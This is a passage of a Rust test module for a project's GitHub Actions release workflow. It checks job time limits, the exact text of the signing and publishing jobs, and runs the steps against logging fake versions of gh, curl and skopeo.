    /// `xtask/src/payload.rs` says, which a test of xtask holds to what `expected` returns.
    fn assets() -> u64 {
        let text = std::fs::read_to_string(root().join("xtask/src/payload.rs"))
            .expect("xtask/src/payload.rs");
        let line = text
            .lines()
            .find_map(|line| line.strip_prefix("pub const ASSET_COUNT: usize = "))
            .expect("payload.rs has no ASSET_COUNT");
        line.trim_end_matches(';').parse().expect("a count")
    }

    /// Whether the limit of `job` leaves time beside its steps: 5 minutes for the runner between them, so
    /// the cleanup at the end runs, and 5 minutes up to the 360 after which GitHub ends the job of a hosted
    /// runner, whatever the file says. A job that GitHub ends runs no cleanup.
    fn time_left(job: &str) -> Result<(), String> {
        let total: u64 = steps(job).iter().map(|step| minutes(step)).sum();
        let limit: u64 = job
            .lines()
            .find_map(|line| line.strip_prefix("    timeout-minutes: "))
            .and_then(|limit| limit.parse().ok())
            .ok_or("the job has no limit")?;
        if limit < total + 5 {
            return Err(format!(
                "the job limit {limit} is not 5 above its steps, {total}"
            ));
        }
        if limit > 355 {
            return Err(format!(
                "the job limit {limit} is above 355, and GitHub ends the job at 360"
            ));
        }
        Ok(())
    }

    /// Each helper step outlasts the phases of the helper, and the job outlasts its steps, so the
    /// helper names its own failure and the cleanup has its time. The draft stage has the time to
    /// delete and to upload each asset, and the limit of its step is the sum to the minute, so
    /// the sum of the comment beside the step is the one of the code.
    #[test]
    fn publish_gives_the_helper_the_time_of_its_phases() {
        let job = job();
        let first = seconds("publish.rs", "first:");
        let settle = seconds("publish.rs", "settle:");
        let json = seconds("publish/write.rs", "pub(super) const JSON_WRITE:");
        let upload = seconds("publish/write.rs", "const UPLOAD:");
        let push = seconds("publish/write.rs", "const PUSH:");
        let payload = 15 * 60;
        let assets = assets();
        // The first read, and per write its guard read, its wait, the write and the read after it.
        // The draft stage writes the draft and its assets, and the final stage the image.
        let start = first;
        let draft = start
            + (settle + first + settle + json + settle)
            + assets * (3 * settle + json)
            + assets * (3 * settle + upload);
        let said = format!("SHA256SUMS and its signature: {draft} s,");
        assert!(
            release_workflow().contains(&said),
            "the comment beside Publish the draft does not give the sum {draft} s"
        );
        // The image, the publication, and the check after it.
        let release = start + (2 * settle + push) + (3 * settle + json) + settle;
        let said = format!("the check 120 s: {release} s, and 15 minutes");
        assert!(
            release_workflow().contains(&said),
            "the comment beside Publish the release does not give the sum {release} s"
        );
        assert_eq!(
            minutes(&step(&job, "Publish the draft")) * 60,
            (draft + payload).div_ceil(60) * 60,
            "the limit of Publish the draft is not the sum of its phases"
        );
        assert_eq!(
            minutes(&step(&job, "Publish the release")) * 60,
            (release + payload).div_ceil(60) * 60,
            "the limit of Publish the release is not the sum of its phases"
        );
        assert_eq!(time_left(&job), Ok(()));
        // The limit of the job at the sum of its steps, and one minute to each side of the two bounds.
        let total: u64 = steps(&job).iter().map(|step| minutes(step)).sum();
        for (limit, passes) in [
            (total, false),
            (total + 4, false),
            (total + 5, true),
            (355, true),
            (356, false),
        ] {
            let text = job.replacen(
                "\n    timeout-minutes: 353\n",
                &format!("\n    timeout-minutes: {limit}\n"),
                1,
            );
            assert!(limit == 353 || text != job, "the limit is not 353");
            assert_eq!(time_left(&text).is_ok(), passes, "{limit}");
        }
    }

    const DIGEST: &str = "sha256:2222222222222222222222222222222222222222222222222222222222222222";
    const GH_NEW: &str =
        "gh version 2.104.0 (2026-11-10)\nhttps://github.com/cli/cli/releases/tag/v2.104.0";

    /// A runner for the steps of `publish`: a directory with the fakes, the temporary directory
    /// of the runner, and the files of GitHub's environment.
    struct Runner {
        dir: tempfile::TempDir,
        job: String,
        /// The variables of the fakes, and replacements of the steps' own values.
        vars: BTreeMap<String, String>,
    }

    /// The tools that the scripts call besides the fakes. A GNU `sha256sum` alone has
    /// `--strict`, and a Mac may carry it as `gsha256sum`.
    const TOOLS: [&str; 16] = [
        "bash", "cat", "chmod", "cp", "env", "find", "grep", "gzip", "ln", "mkdir", "rm", "sed",
        "tar", "tee", "tr", "wc",
    ];

    fn which(tool: &str) -> Option<PathBuf> {
        std::env::var_os("PATH").and_then(|path| {
            std::env::split_paths(&path)
                .map(|dir| dir.join(tool))
                .find(|candidate| candidate.is_file())
        })
    }

    fn write(path: &Path, text: &str, mode: u32) {
        use std::os::unix::fs::PermissionsExt;
        std::fs::create_dir_all(path.parent().expect("a directory")).expect("the directory");
        std::fs::write(path, text).expect("the file");
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).expect("the mode");
    }

    /// The fakes log each call to `$FAKE/log`, one line each.
    const FAKE_GH: &str = "#!/bin/sh\necho \"gh $*\" >> \"$FAKE/log\"\ncase \"$FAKE_GH\" in\nfail) exit 1 ;;\n*) printf '%s\\n' \"$FAKE_GH\" ;;\nesac\n";
    const FAKE_TIMEOUT: &str = "#!/bin/sh\nshift\n[ -n \"$FAKE_HANG\" ] && [ \"$(command -v \"$1\")\" = \"$FAKE_HANG\" ] && exit 124\nexec \"$@\"\n";
    /// What a program of the job sees: its home, its configuration of gh, its login, the files
    /// in its home, and the gh and the skopeo of its path.
    const SEES: &str = "home=$HOME gh=$GH_CONFIG_DIR auth=$REGISTRY_AUTH_FILE files=$(find \"$HOME\" -type f 2>/dev/null | wc -l | tr -d ' ') path-gh=$(command -v gh) path-skopeo=$(command -v skopeo) inherited=$(env | grep -cE '^(XDG_|DOCKER_CONFIG|CONTAINERS_|REGISTRIES_CONFIG_PATH|GH_ENTERPRISE_TOKEN|GITHUB_ENTERPRISE_TOKEN|GH_REPO)') host=$GH_HOST";
    const FAKE_SKOPEO: &str = r#"#!/bin/sh
echo "skopeo $*" >> "$FAKE/log"
[ "$1" = login ] && echo "sees-skopeo SEES" >> "$FAKE/log"
case "$1" in
--version) [ -f "$FAKE/skopeo" ] || exit 1; cat "$FAKE/skopeo" ;;
login)
  file=$3
  cat > "$FAKE/password"
  case "$FAKE_LOGIN" in
  refuse) printf '{"auths":{}}' > "$file"; echo "Error: authenticating creds for ghcr.io: denied" >&2; exit 1 ;;
  none) ;;
  wide) printf '{}' > "$file"; chmod 0644 "$file" ;;
  *) printf '{"auths":{}}' > "$file" ;;
  esac ;;
*) exit 9 ;;
esac
"#;
    const FAKE_CURL: &str = "#!/bin/sh\necho \"curl $*\" >> \"$FAKE/log\"\nwhile [ $# -gt 0 ]; do [ \"$1\" = -o ] && out=$2; shift; done\ncp \"$FAKE_TARBALL\" \"$out\"\n";
    /// GNU `stat` for the check of skopeo: its owner and its mode come from `FAKE_STAT`.
    const FAKE_STAT: &str = "#!/bin/sh\ncase \"$1\" in\n--version) echo 'stat (GNU coreutils) 9.4' ;;\n*) echo \"$FAKE_STAT\" ;;\nesac\n";
    const FAKE_HELPER: &str = "#!/bin/sh\necho \"helper $*\" >> \"$FAKE/log\"\n[ \"$2\" = check-signature ] || echo \"sees-helper SEES tmp=$TMPDIR\" >> \"$FAKE/log\"\ncase \"$2\" in\ncheck-key) exit \"${FAKE_KEY_EXIT:-0}\" ;;\ncheck-signature) exit \"${FAKE_SIGNATURE_EXIT:-0}\" ;;\ncheck-payload) exit \"${FAKE_PAYLOAD_EXIT:-0}\" ;;\nesac\n[ \"$2\" = check-statements ] && exit \"${FAKE_STATEMENTS_EXIT:-0}\"\ncase \"$4\" in\ndraft) echo next=publish ;;\nfinal) echo \"$FAKE_VERIFIED\"; exit \"${FAKE_FINAL_EXIT:-0}\" ;;\nesac\n";
    /// The commit of the run and of the plan.
    const COMMIT: &str = "3333333333333333333333333333333333333333";
    /// The version of the plan of the fake run.
    const VERSION: &str = "0.1.0-alpha.7";
    /// The files of the payload that the statements name, with their bytes.
    const PAYLOAD_FILES: [(&str, &str); 4] = [
        ("tadoru-0.1.0-alpha.7-linux-amd64.tar.gz", "amd64"),
        ("tadoru-0.1.0-alpha.7-linux-arm64.tar.gz", "arm64"),
        (
            "tadoru-image-digest.txt",
            "ghcr.io/bitcldr/tadoru@sha256:2\n",
        ),
        ("tadoru-install.sh", "#!/bin/sh\n"),
    ];
    /// The macOS archive of the payload, where the plan names one.
    const MACOS_FILE: (&str, &str) = ("tadoru-0.1.0-alpha.7-macos-arm64.tar.gz", "macos");

    /// Writes `files` and their `SHA256SUMS` into `dir`, and gives the SHA-256 of that list.
    fn write_payload(dir: &Path, files: &[(&str, &str)]) -> String {
        let mut sums = String::new();
        for (name, text) in files {
            write(&dir.join(name), text, 0o644);
            let digest = format!("{:x}", sha2::Sha256::digest(text.as_bytes()));
            sums.push_str(&format!("{digest}  {name}\n"));
        }
        write(&dir.join("SHA256SUMS"), &sums, 0o644);
        format!("{:x}", sha2::Sha256::digest(sums.as_bytes()))
    }

    impl Runner {
        /// A runner where every gate passes, or None where a host other than Linux lacks a GNU
        /// `sha256sum`.
        fn new() -> Option<Self> {
            let dir = tempfile::tempdir().expect("a temporary directory");
            let bin = dir.path().join("bin");
            std::fs::create_dir(&bin).expect("bin");
            let sha = ["sha256sum", "gsha256sum"].iter().rev().find_map(|tool| {
                let path = which(tool)?;
                let gnu = Command::new(&path).arg("--version").output().ok()?;
                gnu.status.success().then_some(path)
            });
            // CI runs Linux, where a skip would hide that nothing ran.
            let Some(sha) = sha else {
                if cfg!(target_os = "linux") {
                    panic!("this Linux host has no GNU sha256sum");
                }
                eprintln!("skipped: no GNU sha256sum on this host");
                return None;
            };
            std::os::unix::fs::symlink(sha, bin.join("sha256sum")).expect("a link");
            for tool in TOOLS {
                let path = which(tool).unwrap_or_else(|| panic!("this host has no {tool}"));
                std::os::unix::fs::symlink(path, bin.join(tool)).expect("a link");
            }
            // The gh of the runner, which the job never runs, and no skopeo on the path: the job
            // runs the skopeo of the package alone.
            for (name, text) in [
                ("gh", FAKE_GH),
                ("timeout", FAKE_TIMEOUT),
                ("curl", FAKE_CURL),
                ("stat", FAKE_STAT),
            ] {
                write(&bin.join(name), text, 0o755);
            }
            let fake = dir.path().join("fake");
            let sees = |text: &str| text.replace("SEES", SEES);
            write(&fake.join("usr-bin/skopeo"), &sees(FAKE_SKOPEO), 0o755);
            write(&fake.join("policy.json"), "{}", 0o644);
            write(&fake.join("skopeo"), "skopeo version 1.13.3\n", 0o644);
            write(&fake.join("log"), "", 0o644);
            write(&fake.join("helper"), &sees(FAKE_HELPER), 0o644);
            std::fs::create_dir(dir.path().join("temp")).expect("the runner's temp");
            let sums_digest = write_payload(&fake.join("payload"), &PAYLOAD_FILES);
            // The release of gh that the step installs, with a fake gh of the wanted version.
            let tree = dir.path().join("tree");
            write(
                &tree.join("gh_2.104.0_linux_amd64/bin/gh"),
                &format!("#!/bin/sh\nprintf '%s\\n' '{GH_NEW}'\n"),
                0o755,
            );
            let tarball = fake.join("gh.tar.gz");
            let made = Command::new("tar")
                .env("COPYFILE_DISABLE", "1")
                .arg("-czf")
                .arg(&tarball)
                .arg("-C")
                .arg(&tree)
                .arg("gh_2.104.0_linux_amd64")
                .status()
                .expect("tar starts");
            assert!(made.success());
            let mut runner = Runner {
                job: job(),
                vars: BTreeMap::new(),
                dir,
            };
            let digest = runner.sha256(&tarball);
            let fake_dir = fake.display().to_string();
            let temp = runner.temp().display().to_string();
            for (name, value) in [
                ("FAKE", fake_dir.clone()),
                ("FAKE_GH", GH_NEW.to_owned()),
                ("FAKE_HANG", String::new()),
                ("FAKE_LOGIN", "ok".to_owned()),
                ("FAKE_TARBALL", tarball.display().to_string()),
                ("FAKE_STAT", "0 755".to_owned()),
                ("FAKE_VERIFIED", "verified=v0.1.0-alpha.7".to_owned()),
                ("GH_SHA256", digest),
                ("SKOPEO", format!("{fake_dir}/usr-bin/skopeo")),
                ("POLICY", format!("{fake_dir}/policy.json")),
                ("HOME", format!("{temp}/release-home")),
                ("GH_CONFIG_DIR", format!("{temp}/release-home/gh")),
                ("REGISTRY_USER", "owner".to_owned()),
                ("REGISTRY_PASSWORD", "the-token".to_owned()),
                ("GH_TOKEN", "the-token".to_owned()),
                ("SUMS", sums_digest),
                ("IMAGE_DIGEST", DIGEST.to_owned()),
                ("INHERIT_GITHUB_SHA", COMMIT.to_owned()),
                ("PLANNED", COMMIT.to_owned()),
                ("VERSION", VERSION.to_owned()),
                ("MACOS", "false".to_owned()),
                ("FILES_BUNDLE", format!("{temp}/files.bundle")),
                ("IMAGE_BUNDLE", format!("{temp}/image.bundle")),
            ] {
                runner.vars.insert(name.to_owned(), value);
            }
            Some(runner)
        }

        fn set(&mut self, name: &str, value: &str) -> &mut Self {
            self.vars.insert(name.to_owned(), value.to_owned());
            self
        }

        /// Adds the macOS archive to the payload that the build job hands on, and to its sums. The
        /// plan of the run stays as it is.
        fn with_macos_archive(&mut self) {
            let mut files = PAYLOAD_FILES.to_vec();
            files.insert(2, MACOS_FILE);
            let sums = write_payload(&self.path("fake/payload"), &files);
            self.set("SUMS", &sums);
        }

        fn path(&self, name: &str) -> PathBuf {
            self.dir.path().join(name)
        }

        fn temp(&self) -> PathBuf {
            self.path("temp")
        }

        fn sha256(&self, file: &Path) -> String {
            let out = Command::new(self.path("bin/sha256sum"))
                .arg(file)
                .output()
                .expect("sha256sum starts");
            String::from_utf8_lossy(&out.stdout)[..64].to_owned()
        }

        fn log(&self) -> String {
            std::fs::read_to_string(self.path("fake/log")).expect("the log")
        }

        /// The lines of a file of GitHub's environment.
        fn lines(&self, name: &str) -> Vec<String> {
            std::fs::read_to_string(self.temp().join(name))
                .unwrap_or_default()
                .lines()
                .map(str::to_owned)
                .collect()
        }

        /// What a download step leaves. The plan names the digest of the fake helper.
        fn download(&self, name: &str) {
            let temp = self.temp();
            match name {
                "Download the plan" => {
                    let plan = format!(
                        "{{\n  \"sha\": \"{}\",\n  \"helper_sha256\": \"{}\"\n}}\n",
                        self.vars.get("PLAN_SHA").map_or(COMMIT, String::as_str),
                        self.sha256(&self.path("fake/helper"))
                    );
                    write(&temp.join("release-plan/plan.json"), &plan, 0o644);
                }
                "Download the helper" => {
                    let helper = std::fs::read_to_string(self.path("fake/helper")).expect("helper");
                    write(&temp.join("release-helper/xtask"), &helper, 0o644);
                }
                "Download the payload" => {
                    let payload = temp.join("release-payload");
                    std::fs::create_dir_all(&payload).expect("the payload");
                    for entry in std::fs::read_dir(self.path("fake/payload")).expect("the fake") {
                        let entry = entry.expect("an entry");
                        std::fs::copy(entry.path(), payload.join(entry.file_name()))
                            .expect("a copy");
                    }
                }
                "Download the signature" => {
                    write(&temp.join("release-signature/SHA256SUMS.sig"), "sig", 0o644);
                }
                "Upload the signature" | "Upload the list" => {}
                "Download the list" => {
                    let list = temp.join("release-list");
                    std::fs::create_dir_all(&list).expect("the list");
                    std::fs::copy(
                        self.path("fake/payload/SHA256SUMS"),
                        list.join("SHA256SUMS"),
                    )
                    .expect("a copy");
                }
                // The attestation steps are actions of GitHub. The fake logs where they run.
                "Attest the files" | "Attest the image" => {
                    let log = self.path("fake/log");
                    let mut text = std::fs::read_to_string(&log).expect("the log");
                    text.push_str(&format!("attest {name}\n"));
                    std::fs::write(&log, text).expect("the log");
                }
                other => panic!("no fake of the action of {other}"),
            }
        }

        /// Runs one step, as the runner does: GitHub's files, the job env, the step env with
        /// each expression replaced, and the PATH of the fakes behind what GITHUB_PATH added.
        fn run(&self, step: &str) -> bool {
            let temp = self.temp();
            let mut path: Vec<String> = self.lines("path");
            path.reverse();
            path.push(self.path("bin").display().to_string());
            let mut command = Command::new(self.path("bin/bash"));
            command
                .args([
                    "--noprofile",
                    "--norc",
                    "-eo",
                    "pipefail",
                    "-c",
                    &script(step),
                ])
                .env_clear()
                .env("PATH", path.join(":"))
                .env("HOME", self.dir.path())
                .env("LC_ALL", "C")
                .env("RUNNER_TEMP", &temp)
                .env("GITHUB_ENV", temp.join("env"))
                .env("GITHUB_PATH", temp.join("path"))
                .env("GITHUB_STEP_SUMMARY", temp.join("summary"));
            // What the environment of the runner gives every step, before the step's own env.
            for (name, value) in &self.vars {
                if let Some(name) = name.strip_prefix("INHERIT_") {
                    command.env(name, value);
                }
            }
            for line in self.lines("env") {
                let (name, value) = line.split_once('=').expect("NAME=value");
                command.env(name, value);
            }
            for (name, value) in step_env(step) {
                let value = match self.vars.get(&name) {
                    Some(value) => value.clone(),
                    None if value.contains("${{") => panic!("no value for {name}"),
                    None => value,
                };
                command.env(name, value);
            }
            for (name, value) in &self.vars {
                if name.starts_with("FAKE") {
                    command.env(name, value);
                }
            }
            let out = command.output().expect("bash starts");
            eprintln!(
                "{}\n{}{}",
                step.lines().next().unwrap_or_default(),
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            out.status.success()
        }

        /// Runs the job up to its first failure, then the cleanup. The name of the step that
        /// failed, if one did. The install of skopeo, which needs root and the archive of Ubuntu,
        /// does not run: the fakes stand in for what it installs.
        fn job(&self) -> Option<String> {
            let mut failed = None;
            let mut cleanup = None;
            for step in steps(&self.job) {
                let name = step.lines().next().unwrap_or_default();
                let name = name.strip_prefix("name: ").unwrap_or(name).to_owned();
                if step.contains("if: always()") {
                    cleanup = Some(step);
                } else if failed.is_some() || name == "Install skopeo" {
                } else if step.contains("uses: ") {
                    self.download(&name);
                } else if !self.run(&step) {
                    failed = Some(name);
                }
            }
            assert!(
                self.run(&cleanup.expect("a cleanup step")),
                "the cleanup failed"
            );
            for name in ["registry-auth.json", "release-home", "release-bin", "tmp"] {
                assert!(!self.temp().join(name).exists(), "{name} outlives the job");
            }
            failed
        }

        /// The calls of the helper that come after gh, skopeo and the login: all but the check of the
        /// signature, which `the_signature_is_checked_before_any_download_or_login` holds.
        fn helper(&self) -> Vec<String> {
            self.log()
                .lines()
                .filter_map(|line| line.strip_prefix("helper "))
                .filter(|call| !call.starts_with("release check-signature "))
                .map(str::to_owned)
                .collect()
        }
    }

    fn stage(stage: &str, runner: &Runner) -> String {
        // The final stage takes the two bundles too.
        let bundles = match stage {
            "final" => format!(
                " --files {t}/files.bundle --image {t}/image.bundle",
                t = runner.temp().display()
            ),
            _ => String::new(),
        };
        format!(
            "release publish --stage {stage} --plan {t}/release-plan/plan.json --payload {t}/release-payload --sums {sums} --image-digest {DIGEST} --signature {t}/release-signature/SHA256SUMS.sig{bundles}",
            t = runner.temp().display(),
            sums = runner.vars["SUMS"],
        )
    }

    /// The call of the helper that checks the two statements.
    fn statements(runner: &Runner) -> String {
        format!(
            "release check-statements --plan {t}/release-plan/plan.json --payload {t}/release-payload --sums {sums} --image-digest {DIGEST} --files {t}/files.bundle --image {t}/image.bundle",
            t = runner.temp().display(),
            sums = runner.vars["SUMS"],
        )
    }

    /// The text of the job `name` of `workflow`.
    fn job_of(workflow: &str, name: &str) -> String {
        jobs(workflow)
            .into_iter()
            .find(|(found, _)| found == name)
            .unwrap_or_else(|| panic!("release.yml has no job {name}"))
            .1
    }

    /// The job `sign`, each byte of it. The maintainer approves a release after a look at the difference
    /// of release.yml, so a change of this job needs the same change here. The names DOWNLOAD and UPLOAD
    /// stand for the two values of `ACTIONS`.
    const SIGN_JOB: &str = r#"  sign:
    name: sign the list of the payload
    needs: [build, list]
    if: github.repository == 'bitcldr/tadoru' && github.event_name == 'push'
    runs-on: ubuntu-24.04
    timeout-minutes: 30
    environment: release
    # No right: the download takes an artifact of this run, which needs none.
    permissions: {}
    outputs:
      signature-artifact-id: ${{ steps.upload-signature.outputs.artifact-id }}
    steps:
      - name: Download the list
        uses: actions/download-artifact@DOWNLOAD
        with:
          artifact-ids: ${{ needs.list.outputs.list-artifact-id }}
          path: ${{ runner.temp }}/release-list
          merge-multiple: true

      # The list is the one of `build`, whatever the job before handed on.
      - name: Compare the list
        env:
          SUMS: ${{ needs.build.outputs.sums }}
        run: |
          set -euo pipefail
          echo "$SUMS  $RUNNER_TEMP/release-list/SHA256SUMS" | sha256sum --check --strict

      # openssl reads the key from a pipe that a builtin of bash fills. So no file and no command line
      # holds the key, and after `export -n` the environment of openssl does not hold it.
      - name: Sign the list
        env:
          KEY: ${{ secrets.RELEASE_SIGNING_KEY }}
        run: |
          set +x
          set -euo pipefail
          export -n KEY
          [ -n "$KEY" ] || { echo "::error::the secret RELEASE_SIGNING_KEY of the environment release is not set. Do not put the key into the secrets of the repository"; exit 1; }
          cd "$RUNNER_TEMP/release-list"
          openssl pkeyutl -sign -rawin -inkey <(printf '%s\n' "$KEY") -in SHA256SUMS -out SHA256SUMS.sig

      - name: Upload the signature
        id: upload-signature
        uses: actions/upload-artifact@UPLOAD
        with:
          name: release-signature
          path: ${{ runner.temp }}/release-list/SHA256SUMS.sig
          retention-days: 30
          if-no-files-found: error
"#;
    /// The two actions of these texts: the commit of each one, and its version.
    const ACTIONS: [(&str, &str); 2] = [
        (
            "DOWNLOAD",
            "9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2",
        ),
        (
            "UPLOAD",
            "cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2",
        ),
    ];
    /// The job `publish` from its first line to the end of the step that checks the signature, each byte
    /// of it. Up to there it has no token in a step and writes nothing outside the runner.
    const PUBLISH_TO_CHECK: &str = r#"  publish:
    name: publish
    needs: [plan, build, image, unit, installer, oldest-libc, macos, sign]
    # Each event that reaches here passed the condition of `plan`. Only a tag push publishes: a
    # run by hand stops after the tests, and the helper refuses to publish its plan too. A fork
    # signs and publishes nothing, whatever variables and secrets it has.
    if: github.repository == 'bitcldr/tadoru' && github.event_name == 'push'
    # A hosted runner, with the write token there.
    runs-on: ubuntu-24.04
    # Above the sum of the step limits below (346), so each step, and the cleanup last, has its
    # time.
    timeout-minutes: 353
    # The release, its assets and its tag, and the image. The OIDC token and the attestations are
    # for the provenance statements alone, and no other job holds them.
    permissions:
      contents: write
      packages: write
      id-token: write
      attestations: write
    concurrency:
      group: release-publish
      queue: max
      cancel-in-progress: false
    env:
      # The reader of skopeo knows the messages of the C locale alone.
      LC_ALL: C
    steps:
      # REGISTRY_AUTH_FILE is the login of skopeo, for this job alone: in the temporary directory
      # of the runner, never in the workspace, a cache or an artifact, and removed by the last
      # step. skopeo and the helper read it from the environment. gh, skopeo and the helper run
      # with a home of their own, the checked programs of release-bin first on the path, and
      # temporary files of their own, so they read nothing that the image of the runner keeps in
      # its home.
      - name: Name the files
        timeout-minutes: 2
        run: |
          set -euo pipefail
          rm -rf "$RUNNER_TEMP/release-plan" "$RUNNER_TEMP/release-helper" "$RUNNER_TEMP/release-payload"
          rm -rf "${RUNNER_TEMP:?}/release-home" "${RUNNER_TEMP:?}/release-bin" "${RUNNER_TEMP:?}/tmp"
          rm -rf "${RUNNER_TEMP:?}/release-signature"
          rm -f "$RUNNER_TEMP/registry-auth.json"
          mkdir -m 0700 "$RUNNER_TEMP/release-home" "$RUNNER_TEMP/release-bin" "$RUNNER_TEMP/tmp"
          {
            echo "PLAN=$RUNNER_TEMP/release-plan/plan.json"
            echo "HELPER=$RUNNER_TEMP/release-helper/xtask"
            echo "PAYLOAD=$RUNNER_TEMP/release-payload"
            echo "SIGNATURE=$RUNNER_TEMP/release-signature/SHA256SUMS.sig"
            echo "REGISTRY_AUTH_FILE=$RUNNER_TEMP/registry-auth.json"
            echo "TMPDIR=$RUNNER_TEMP/tmp"
          } >> "$GITHUB_ENV"
          echo "$RUNNER_TEMP/release-bin" >> "$GITHUB_PATH"

      # Say at once which tool the image of the runner lacks. The checks of the helper and of
      # skopeo read the output of GNU sha256sum and GNU stat.
      - name: Check the tools
        timeout-minutes: 2
        run: |
          set -euo pipefail
          for tool in curl find grep ln sed sha256sum stat tar timeout; do
            command -v "$tool" >/dev/null || { echo "::error::$tool is missing"; exit 1; }
          done
          for tool in sha256sum stat; do
            "$tool" --version | sed -n 1p | grep -q 'GNU coreutils' \
              || { echo "::error::$tool is not the one of GNU coreutils"; exit 1; }
          done

      # An action of this job runs with its write token, whatever the env of a step gives. So each
      # action of this workflow is pinned by its commit, not by a tag that can move: the actions
      # of `plan` and `build` make the helper and the payload that this job trusts.
      - name: Download the plan
        timeout-minutes: 5
        uses: actions/download-artifact@DOWNLOAD
        with:
          artifact-ids: ${{ needs.plan.outputs.plan-artifact-id }}
          path: ${{ runner.temp }}/release-plan
          merge-multiple: true

      - name: Download the helper
        timeout-minutes: 5
        uses: actions/download-artifact@DOWNLOAD
        with:
          artifact-ids: ${{ needs.plan.outputs.helper-artifact-id }}
          path: ${{ runner.temp }}/release-helper
          merge-multiple: true

      - name: Download the payload
        timeout-minutes: 10
        uses: actions/download-artifact@DOWNLOAD
        with:
          artifact-ids: ${{ needs.build.outputs.payload-artifact-id }}
          path: ${{ runner.temp }}/release-payload
          merge-multiple: true

      # The signature of `sign`. The helper holds it to SHA256SUMS and to the release key before any
      # request, in each stage, and it is the last asset of the release.
      - name: Download the signature
        timeout-minutes: 5
        uses: actions/download-artifact@DOWNLOAD
        with:
          artifact-ids: ${{ needs.sign.outputs.signature-artifact-id }}
          path: ${{ runner.temp }}/release-signature
          merge-multiple: true

      # The same check as in `build`.
      - name: Check the helper
        timeout-minutes: 2
        run: |
          set -euo pipefail
          want=$(sed -n 's/^  "helper_sha256": "\([0-9a-f]\{64\}\)",\{0,1\}$/\1/p' "$PLAN")
          [ "$(printf '%s\n' "$want" | grep -c .)" = 1 ] \
            || { echo "::error::plan.json holds no single helper_sha256"; exit 1; }
          echo "$want  $HELPER" | sha256sum --check --strict
          chmod 0755 "$HELPER"

      # Before any write: the commit of this run is the planned commit, which the statements name,
      # and the files of the payload are the bytes of SHA256SUMS of the build job. Nothing writes the
      # payload after this step, so the attestations read these bytes.
      - name: Check the commit
        timeout-minutes: 2
        env:
          PLANNED: ${{ needs.plan.outputs.sha }}
          VERSION: ${{ needs.plan.outputs.version }}
          MACOS: ${{ needs.plan.outputs.macos }}
          SUMS: ${{ needs.build.outputs.sums }}
        run: |
          set -euo pipefail
          sha=$(sed -n 's/^  "sha": "\([0-9a-f]\{40\}\)",\{0,1\}$/\1/p' "$PLAN")
          [ "$(printf '%s\n' "$sha" | grep -c .)" = 1 ] \
            || { echo "::error::plan.json holds no single sha"; exit 1; }
          if [ "$GITHUB_SHA" != "$PLANNED" ] || [ "$PLANNED" != "$sha" ]; then
            echo "::error::this run is of $GITHUB_SHA, the plan job planned ${PLANNED:-nothing}, and plan.json names $sha; they must be one commit"
            exit 1
          fi
          found=$(sha256sum < "$PAYLOAD/SHA256SUMS")
          found=${found%% *}
          if [ "$found" != "$SUMS" ]; then
            echo "::error::SHA256SUMS of the payload has the SHA-256 $found, and the build job gave ${SUMS:-nothing}"
            exit 1
          fi
          # The helper writes the lines in the order of the names.
          listed=$(sed 's/^[0-9a-f]\{64\}  //' "$PAYLOAD/SHA256SUMS")
          names=("tadoru-$VERSION-linux-amd64.tar.gz" "tadoru-$VERSION-linux-arm64.tar.gz")
          case "$MACOS" in
            true) names+=("tadoru-$VERSION-macos-arm64.tar.gz") ;;
            false) ;;
            *) echo "::error::the plan says '$MACOS' for the macOS archive"; exit 1 ;;
          esac
          want=$(printf '%s\n' "${names[@]}" tadoru-image-digest.txt tadoru-install.sh)
          if [ "$listed" != "$want" ]; then
            echo "::error::SHA256SUMS lists other files than the archives of the plan, the image digest and the install script"
            exit 1
          fi
          (cd "$PAYLOAD" && sha256sum --check --strict --quiet SHA256SUMS)

      # The signature, before the download of gh and before the login: this step asks nothing of any
      # service. The two stages check it again, right before their first request.
      - name: Check the signature
        timeout-minutes: 10
        env:
          SUMS: ${{ needs.build.outputs.sums }}
          IMAGE_DIGEST: ${{ needs.build.outputs.image-digest }}
        run: |
          set -euo pipefail
          "$HELPER" release check-signature --plan "$PLAN" --payload "$PAYLOAD" \
            --sums "$SUMS" --image-digest "$IMAGE_DIGEST" --signature "$SIGNATURE"
"#;

    /// The text of `text` from its line `first` up to the next line that is not deeper, with every
    /// comment line and blank line in it. The blank lines and the comments of what follows are cut.
    fn block(text: &str, first: &str) -> Option<String> {
        let indent = |line: &str| line.len() - line.trim_start_matches(' ').len();
        let depth = indent(first);
        let mut lines = text.split('\n').skip_while(|line| *line != first);
        let mut found = vec![lines.next()?];
        found.extend(lines.take_while(|line| {
            indent(line) > depth || line.trim().is_empty() || line.trim_start().starts_with('#')
        }));
        while found.last().is_some_and(|line| {
            line.trim().is_empty() || (indent(line) <= depth && line.trim_start().starts_with('#'))
        }) {
            found.pop();
        }
        Some(found.join("\n") + "\n")
    }

    /// The first line where `found` is not `expected`.
    fn difference(found: &str, expected: &str) -> Option<String> {
        if found == expected {
            return None;
        }
        let at = found
            .split('\n')
            .zip(expected.split('\n'))
            .take_while(|(found, expected)| found == expected)
            .count();
        let line = |text: &str| text.split('\n').nth(at).unwrap_or("its end").to_owned();
        Some(format!(
            "line {}: `{}`, and not `{}`",
            at + 1,
            line(found),
            line(expected)
        ))
    }

    /// The lines of `text` with exactly `indent` spaces before them that are no comment, up to their
    /// first colon.
    fn keys(text: &str, indent: usize) -> Vec<&str> {
        text.split('\n')
            .filter_map(|line| line.strip_prefix(" ".repeat(indent).as_str()))
            .filter(|rest| !rest.trim().is_empty() && !rest.starts_with([' ', '#']))
            .map(|rest| rest.split(':').next().unwrap_or_default())
            .collect()
    }

    /// `text` with no space, line break, quote or backslash, in lower case: YAML and the expressions of
    /// GitHub take each of these in many forms.
    fn flat(text: &str) -> String {
        text.chars()
            .filter(|c| !c.is_whitespace() && !['"', '\'', '\\'].contains(c))
            .collect::<String>()
            .to_lowercase()
    }

    /// The lines of `text` that are no comment.
    fn code(text: &str) -> String {
        text.split('\n')
            .filter(|line| !line.trim_start().starts_with('#'))
            .collect::<Vec<_>>()
            .join("\n")
    }

    /// `text` up to its line `jobs:` with that line, and what follows. A job is read in the second part
    /// alone, so a text of the first part that looks like a job is none.
    fn at_jobs(text: &str) -> (&str, &str) {
        let line = "\njobs:\n";
        text.split_at(text.find(line).map_or(text.len(), |at| at + line.len()))
    }

